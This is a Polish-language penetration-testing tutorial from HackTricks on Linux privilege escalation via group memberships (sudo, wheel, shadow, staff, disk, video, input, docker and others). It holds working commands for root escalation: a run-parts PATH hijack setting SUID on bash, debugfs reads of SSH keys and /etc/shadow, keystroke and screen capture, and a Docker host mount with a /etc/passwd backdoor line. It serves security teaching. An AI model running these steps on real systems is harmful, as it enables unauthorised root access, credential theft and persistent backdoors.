# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Ciekawe grupy — eskalacja uprawnień w Linuksie

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Grupy sudo/administracyjne

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE — metoda 1**

**Czasami** w polityce **/etc/sudoers** systemu (lub w dołączonym do niej pliku) znajdują się wpisy takie jak:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Oznacza to, że każdy użytkownik pasujący do jednego z tych wpisów może uruchomić dowolne polecenie jako dowolny użytkownik docelowy za pośrednictwem `sudo` (z zastrzeżeniem pozostałych reguł polityki).<sup>[[3]](#references)</sup>

Jeśli tak jest, **aby uzyskać uprawnienia roota, wystarczy wykonać**:

```
sudo su
```

Jeśli `sudo -l` zezwala na ograniczone wywołanie `adduser`, podając wyłącznie nazwę użytkownika, sprawdź, czy tworzy ono grupę podstawową o tej samej nazwie, jeśli jeszcze nie istnieje. Nowe konto w tej grupie może uzyskać uprawnienia, jeśli obowiązująca polityka sudoers już je przyznaje grupie `%group`; przed uznaniem tego za ścieżkę eskalacji sprawdź zarówno sposób tworzenia grup, jak i regułę dotyczącą grupy. Tworzenie konta zmienia system, dlatego najpierw sprawdź politykę.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE — metoda 2

Znajdź wszystkie pliki binarne z ustawionym bitem SUID i sprawdź, czy wśród nich jest plik **Pkexec**:

```bash
find / -perm -4000 2>/dev/null
```

Jeśli **pkexec jest plikiem binarnym z bitem SUID**, może uruchomić program jako inny użytkownik tylko wtedy, gdy polkit autoryzuje żądane działanie; sam bit SUID nie gwarantuje uprawnień roota. Zamiast zakładać, że członkostwo w grupie **sudo** lub **admin** wystarczy, sprawdź zainstalowaną politykę oraz autoryzację bieżącej sesji docelowej.<sup>[[4]](#references)[[5]](#references)</sup>

W przypadku odrębnej ścieżki [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt) najpierw sprawdź, czy `pkexec` jest plikiem wykonywalnym z ustawionym bitem **SUID, należącym do roota** . Zainstalowany plik binarny bez tego bitu nie umożliwia opisanej w poradniku lokalnej eskalacji uprawnień za pomocą SUID. Nadrzędny numer wersji to tylko wskazówka: dystrybucje mogą [dodać poprawkę do starszych wersji pakietu](https://ubuntu.com/security/CVE-2021-4034), dlatego zanim uznasz pakiet za podatny, sprawdź zainstalowany pakiet dostawcy i zastosowane zabezpieczenia.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) to inna ścieżka w polkit: wyścig autoryzacji D-Bus, a nie luka SUID w `pkexec`. Sprawdź zainstalowany pakiet polkit dostawcy oraz to, czy dostępne uprzywilejowane działanie D-Bus może wprowadzić przydatną zmianę; ścieżka tworzenia konta wymaga również odpowiedniej usługi, takiej jak AccountsService, a dostęp nowej grupy do sudo zależy od obowiązującej polityki sudo. Zgłoszona wersja polkit lub sama zainstalowana usługa to tylko przesłanki, zwłaszcza że dostawcy mogą [dodać poprawki](https://access.redhat.com/security/cve/cve-2021-3560). Pasywne rozpoznanie nie powinno wywoływać wyścigu.

W dystrybucjach, które nadal korzystają ze starszego zaplecza Local Authority, sprawdź jego reguły grup za pomocą:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Nazwy odpowiednich grup i ustawienia domyślne różnią się w zależności od dystrybucji; grupa jest tu przydatna tylko wtedy, gdy wymienia ją lokalna polityka.<sup>[[5]](#references)</sup>

Aby **uzyskać uprawnienia roota, możesz wykonać**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Jeśli spróbujesz uruchomić **pkexec** i zobaczysz ten **błąd**:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

W sesji SSH bez zarejestrowanego agenta uwierzytelniania `pkexec` może zwrócić ten błąd, nawet jeśli polityka zezwalałaby na dane działanie; dokumentacja polkit opisuje `pkttyagent` jako tekstowego agenta uwierzytelniania dla sesji innych niż desktopowe. Dokładne zachowanie zależy od wersji i dystrybucji, dlatego sprawdź lokalne zasady i konfigurację agenta. Jedno z obejść zgłaszanych w przypadku niektórych wersji NixOS polega na użyciu **2 różnych sesji SSH**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

ACL, które odmawia jednemu kontu dostępu do `su`, reguluje dostęp do tego pliku wykonywalnego, a nie każdą ścieżkę do działania zatwierdzonego przez administratora. Jeśli dane uwierzytelniające administratora zostały niezależnie ujawnione, sprawdź, czy skuteczna polityka polkit zezwala na odrębne działanie, takie jak uruchomienie przejściowej usługi systemowej za pomocą `systemd-run`, jaką tożsamość akceptuje agent uwierzytelniający i jakiej tożsamości użyje uruchomiona usługa. [Polkit rozróżnia uwierzytelnianie jako właściciel sesji i jako administrator](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), natomiast [systemd-run może zażądać uruchomienia przejściowej usługi przez menedżera systemu](https://systemd.io/CONTROL_GROUP_INTERFACE/). Sam wpis w historii, zainstalowane polecenie ani czytelny plik zasad nie potwierdzają uprawnień ani poprawności danych uwierzytelniających; pasywna analiza nie powinna przesyłać danych uwierzytelniających ani uruchamiać jednostki.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Grupa wheel

Czasami zasady sudoers mogą zawierać także taki wpis:

```
%wheel	ALL=(ALL:ALL) ALL
```

Oznacza to, że każdy użytkownik objęty tym wpisem może uruchomić dowolne polecenie za pomocą `sudo` jako dowolny użytkownik docelowy (z zastrzeżeniem pozostałych zasad).<sup>[[3]](#references)</sup>

W takim przypadku, aby **zostać użytkownikiem root, wystarczy wykonać**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Grupa shadow

W systemach, w których uprawnienia na to pozwalają, użytkownicy z grupy **shadow** mogą **odczytywać** plik **/etc/shadow**; sprawdź rzeczywiste uprawnienia i listy ACL na systemie docelowym:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Odczytaj więc plik i spróbuj **złamać niektóre hashe**.

Krótka uwaga o stanie blokady przy analizie hashy:
- Wpisy zawierające `!` lub `*` zazwyczaj nie umożliwiają interaktywnego logowania hasłem.
- `!hash` oznacza, że hasło zostało zablokowane; pozostałe znaki reprezentują pole hasła sprzed blokady.
- Pole zawierające `*` nie jest prawidłowym hashem `crypt(3)` i uniemożliwia logowanie hasłem UNIX; nie należy na tej podstawie wnioskować, czy hasło było wcześniej ustawione.
Jest to przydatne przy klasyfikowaniu kont nawet wtedy, gdy bezpośrednie logowanie jest zablokowane.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Grupa staff

**staff**: Umożliwia użytkownikom wprowadzanie lokalnych modyfikacji systemu (`/usr/local`) bez uprawnień administratora (pamiętaj, że pliki wykonywalne z `/usr/local/bin` znajdują się w zmiennej PATH każdego użytkownika i mogą „zastępować” pliki wykonywalne o tej samej nazwie z katalogów `/bin` i `/usr/bin`). Porównaj z grupą „adm”, która jest bardziej związana z monitorowaniem i bezpieczeństwem.<sup>[[2]](#references)[[7]](#references)</sup>

W konfiguracjach Debiana, w których `/usr/local/bin` znajduje się przed `/usr/bin` w zmiennej `PATH` (jak w poniższych przykładach), polecenie bez pełnej ścieżki najpierw wskazuje kopię w `/usr/local/bin`; sprawdź rzeczywistą wartość `PATH` na systemie docelowym.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Jeśli uprzywilejowany proces wyszukuje polecenie bez pełnej ścieżki w zapisywalnym katalogu `/usr/local/bin`, podmiana tego polecenia może spowodować jego uruchomienie z uprawnieniami procesu; przed testowaniem sprawdź rzeczywistą ścieżkę i sposób wywołania.

W systemach Ubuntu `pam_motd` uruchamia skrypty wykonywalne za pomocą `run-parts --lsbsysinit` jako root podczas logowania; zadania crona również mogą korzystać z `run-parts`, ale zależy to od dystrybucji i konfiguracji.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Przy nowym logowaniu SSH narzędzie `pspy` może pomóc potwierdzić, czy ta ścieżka jest faktycznie wywoływana na systemie docelowym; umożliwia obserwowanie wierszy poleceń procesów bez uprawnień roota.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Wykorzystanie luki**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Grupa disk

Członkostwo w grupie **disk** może zapewniać bezpośredni dostęp do urządzeń blokowych i często jest **bliskie dostępowi roota**; Debian określa je jako w większości równoważne uprawnieniom roota, ale sprawdź rzeczywiste uprawnienia do urządzeń i układ pamięci masowej w systemie docelowym.<sup>[[7]](#references)</sup>

Typowe ścieżki do urządzeń obejmują `/dev/sd*`, ale w przypadku NVMe i innych układów pamięci masowej stosowane są inne nazwy.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` działa na systemach plików ext2/ext3/ext4; ścieżki takie jak `/root` i `/etc/shadow` powyżej wskazują pliki wewnątrz otwartego systemu plików, natomiast drugi argument polecenia `dump` to ścieżka wyjściowa w macierzystym systemie plików.<sup>[[8]](#references)</sup> Na przykład spowoduje to wyodrębnienie pliku `/tmp/asd1.txt` z otwartego systemu plików do `/tmp/asd2.txt` w macierzystym systemie plików:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

Opcja `-w` otwiera system plików z prawem do odczytu i zapisu, a polecenie `write` kopiuje plik z macierzystego systemu plików do otwartego systemu plików. Unikaj używania tej opcji w zamontowanym, działającym systemie plików, ponieważ bezpośrednie zmiany mogą go uszkodzić; jeśli to możliwe, pracuj na obrazie w trybie offline.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Grupa video

Za pomocą polecenia `w` możesz sprawdzić, **kto jest zalogowany do systemu** ; polecenie wyświetli wynik podobny do poniższego.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

Wpis **tty1** wskazuje pierwszą wirtualną konsolę systemu Linux; sam w sobie nie dowodzi, że użytkownik znajduje się fizycznie przy maszynie, zwłaszcza w kontenerach i innych środowiskach.<sup>[[21]](#references)</sup>

W systemach udostępniających urządzenie bufora ramki z prawem do odczytu członkostwo w grupie **video** może zapewniać dostęp do tego urządzenia. Interfejs bufora ramki systemu Linux opisuje `/dev/fb0` jako urządzenie pamięci, z którego można odczytywać dane i sporządzić zrzut ekranu; ścieżka `/sys/class/graphics/fb0/virtual_size` jest dostępna tylko wtedy, gdy istnieje ten atrybut fbdev w sysfs, dlatego najpierw sprawdź system docelowy.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Jeśli zainstalowana wersja **GIMP** obsługuje importowanie danych surowych, otwórz plik **`screen.raw`** za pomocą tego importera; obsługa i dostępne opcje zależą od wersji oraz wtyczki.<sup>[[22]](#references)</sup>

![Grupa disk – Grupa video: Aby otworzyć obraz surowy, możesz użyć programu GIMP. Wybierz plik screen.raw, a następnie jako typ pliku wybierz Raw image data](<../../../images/image (463).png>)

Ustaw szerokość i wysokość obrazu zgodnie z geometrią bufora ramki; wypróbuj dostępne formaty pikseli/typy obrazu, aż wynik będzie czytelny.<sup>[[9]](#references)</sup>

![Grupa disk – Grupa video: Następnie zmień szerokość i wysokość na wartości używane na ekranie i sprawdź różne typy obrazu (wybierz ten, który najlepiej pokazuje ekran)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Grupa input

W systemach, w których grupa `input` ma prawo odczytu urządzeń zdarzeń klawiatury, jej członek może obserwować surowe naciśnięcia klawiszy z takiego urządzenia. Najpierw sprawdź rzeczywiste uprawnienia i listę ACL: aktywna sesja lokalna może zamiast tego uzyskiwać dostęp za pośrednictwem ACL `uaccess`, a sama nazwa grupy nie gwarantuje dostępu.<sup>[[23]](#references)[[24]](#references)</sup>

Znajdź uchwyt `eventX` klawiatury, sprawdź, czy bieżące konto może odczytywać powiązany z nim węzeł, a następnie monitoruj krótki, autoryzowany test za pomocą `evtest`. **Nie** używaj opcji `--grab`: przejmuje ona wyłączny dostęp i może uniemożliwić innym aplikacjom odbieranie danych wejściowych.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` zgłasza kody klawiszy, a nie gotowy tekst: wartość `1` oznacza naciśnięcie, `0` — zwolnienie, a `2` — powtórzenie. Może to ujawnić klawisze wpisywane w innej sesji za pomocą tej fizycznej klawiatury, w tym dane uwierzytelniające, ale samo w sobie nie zapewnia dostępu roota. Kompozytor pulpitu nie cofa dostępu do surowego węzła urządzenia.<sup>[[25]](#references)</sup>

Informacje o szerszych kontrolach tożsamości i sesji znajdziesz w sekcji [użytkownicy i sesje](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Grupa root

Przynależność do grupy **root** nie nadaje identyfikatora UID użytkownika root, ale pliki zapisywalne przez grupę i należące do `root` mogą nadal być interesujące, gdy korzystają z nich uprzywilejowane usługi lub biblioteki. Przed uznaniem tego za drogę eskalacji uprawnień sprawdź rzeczywiste uprawnienia pliku i sposób jego użycia.

**Sprawdź, które pliki mogą modyfikować członkowie grupy root**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Grupa Docker

W standardowych instalacjach z uprawnieniami root przynależność do grupy `docker` zapewnia dostęp na poziomie root do demona Dockera. Ponieważ montowania bind są domyślnie dostępne do odczytu i zapisu, użytkownik mogący kontrolować tego demona może zamontować hostowy katalog `/` w kontenerze i zmieniać pliki hosta; w praktyce daje to uprawnienia root na hoście.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

Członkostwo w grupie może być niespójne między `/etc/group`, `/etc/gshadow` a bieżącym tokenem procesu. Jeśli użytkownik nie pojawia się w wyniku `id -nG`, ale polecenie `newgrp docker` działa, sprawdź grupę wskazywaną przez `id` w nowej powłoce i przetestuj, czy gniazdo Dockera faktycznie pozwala na zapis i obsługuje demona działającego z uprawnieniami root. Sama nazwa grupy nie potwierdza kontroli nad hostem. Ogranicz czas automatycznego sprawdzania za pomocą `newgrp`, aby monit o hasło nie zatrzymał enumeracji.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Na koniec, jeśli nie podobają ci się żadne z wcześniejszych sugestii lub z jakiegoś powodu nie działają (zapora API Dockera?), zawsze możesz spróbować **uruchomić uprzywilejowany kontener i się z niego wydostać** , jak wyjaśniono tutaj:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Jeśli masz uprawnienia do zapisu w gnieździe Dockera, przeczytaj [**ten wpis o eskalacji uprawnień przez nadużycie gniazda Dockera**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Grupa lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Grupa adm

Zwykle **członkowie** grupy **`adm`** mają uprawnienia do **odczytu plików dziennika** znajdujących się w katalogu _/var/log/_.\
Dlatego, jeśli udało ci się przejąć konto użytkownika należącego do tej grupy, zdecydowanie warto **zajrzeć do dzienników**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Grupy backup / operator / lp / mail

Znaczenie tych grup zależy od usług i dystrybucji. Debian opisuje `backup` jako grupę do delegowanego tworzenia i przywracania kopii zapasowych, `lp` jako grupę demonów drukarek, a `mail` jako grupę dla `/var/mail`; sprawdź więc lokalne uprawnienia, zanim uznasz przynależność do grupy za drogę eskalacji uprawnień.<sup>[[7]](#references)</sup>

Częściej są to wektory **pozyskiwania danych uwierzytelniających** niż bezpośrednie drogi do uzyskania uprawnień root:
- **backup**: może ujawniać archiwa zawierające konfiguracje, klucze, zrzuty baz danych lub tokeny.
- **operator**: dostęp operacyjny zależny od platformy, który może ujawnić wrażliwe dane środowiska uruchomieniowego.
- **lp**: kolejki i bufory wydruku mogą zawierać treść dokumentów.
- **mail**: bufory poczty mogą ujawniać linki do resetowania haseł, kody OTP i wewnętrzne dane uwierzytelniające.

Traktuj przynależność do tej grupy jako istotne ujawnienie danych i sprawdź ponowne użycie haseł/tokenów.

## <span class="translation-source-anchor" id="auth-group"></span>Grupa auth

W systemie OpenBSD, gdy skonfigurowano S/Key, `/etc/skey` należy do użytkownika `root:auth`, a dostęp do zapisanych tam danych wymaga przynależności do grupy `auth`; Dane YubiKey są przechowywane w `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Podatna konfiguracja OpenBSD 6.6 z włączoną funkcją S/Key lub YubiKey pozwalała lokalnym użytkownikom z uprawnieniami `auth` uzyskać uprawnienia roota; Qualys opisuje wymagania wstępne i przebieg wykorzystania podatności, a powiązany PoC je implementuje.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [uwierzytelnianie pkexec/pkttyagent bez sesji graficznej (zgłoszenie NixOS nr 18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups — wiki Debiana](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — strony podręcznika Debiana](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — podręcznik referencyjny polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — podręcznik referencyjny polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Podręcznik zabezpieczania Debiana](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — strona podręcznika systemu Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Urządzenie bufora ramki — dokumentacja jądra Linuksa](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — strony podręcznika Ubuntu](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — strony podręcznika Debiana](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — monitorowanie procesów Linuksa bez uprawnień](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Zarządzanie Dockerem jako użytkownik niebędący rootem](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Uruchamianie kontenerów — dokumentacja Docker](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — strony podręcznika OpenBSD](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — strony podręcznika OpenBSD](https://man.openbsd.org/login_yubikey.8)
- [18] [Podatności uwierzytelniania w OpenBSD — komunikat bezpieczeństwa Qualys](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — lokalny PoC wykorzystania podatności](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — strona podręcznika systemu Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Przydzielone urządzenia w Linuksie (wersja 4.x+)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Import i eksport obrazów — dokumentacja GIMP-a](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Wskazówki dotyczące uprawnień do urządzenia beep — źródła Debiana](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — podręcznik systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Kody zdarzeń wejściowych — dokumentacja jądra Linuksa](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — strony podręcznika Debiana](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
